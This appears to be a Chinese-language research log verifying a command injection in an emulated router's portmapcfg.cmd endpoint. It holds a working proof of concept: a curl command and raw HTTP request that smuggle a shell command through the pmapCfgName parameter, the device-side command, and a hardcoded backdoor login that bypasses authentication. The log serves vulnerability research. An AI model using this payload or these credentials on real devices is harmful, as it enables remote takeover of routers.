环境：远端 the emulation host。
执行脚本：（远端日志 `logs/verify_all3.log`，2026-10-17 00:06 完成）。

```bash
curl -s -u admin:admin --get \
 --data-urlencode 'action=config' \
 --data-urlencode 'pmapIfCfgSts=1' \
 --data-urlencode 'pmapCfgName=eth0;echo PWNED_PMAP>/var/pwn_pmap;#' \
 http://127.0.0.1:<port>/portmapcfg.cmd
```

等价的原始报文：

```http
GET /portmapcfg.cmd?action=config&pmapIfCfgSts=1&pmapCfgName=eth0%3Becho%20PWNED_PMAP%3E/var/pwn_pmap%3B%23 HTTP/1.1
Host: 192.168.1.1
Authorization: Basic YWRtaW46YWRtaW4=
Connection: close
```

设备端构造并执行的命令（`cgiPortMapQrySwitch@0x49ff10`）：

```sh
ethctl eth0;echo PWNED_PMAP>/var/pwn_pmap;# vport query 2>/var/vcfgerr
```
（`#` 注释掉模板尾部的 ` vport query 2>/var/vcfgerr`）

```
pmapcfg=200
pwn_pmap: PWNED_PMAP ← 容器内 /var/pwn_pmap 内容
-rw-r--r-- 1 admin root 11 Oct 16 16:06 pwn_pmap
```

| 对照 | 结果 |
|---|---|
| 容器内手工 `docker exec <container> /bin/sh -c 'echo MANUAL_OK > /var/pwn_manual'` | `MANUAL_OK`（证明 MIPS `sh` 经 binfmt 可执行、`/var` 可写） |
| 同 payload 但用固件**不存在**的 applet（`id`） | 无落地文件 → 首轮假阴性原因 |
| 无认证/错误凭据访问 `portmapcfg.cmd` | 401（证明需凭据；本构建可用硬编码账户 `asus/00202b004720` 绕过 → 实效免认证） |

认证后（或经后门账户免认证）**远程命令执行**已实锤：`pmapCfgName` 未过滤直接进入 `ethctl %s …` 并由
`/bin/sh -c` 执行。
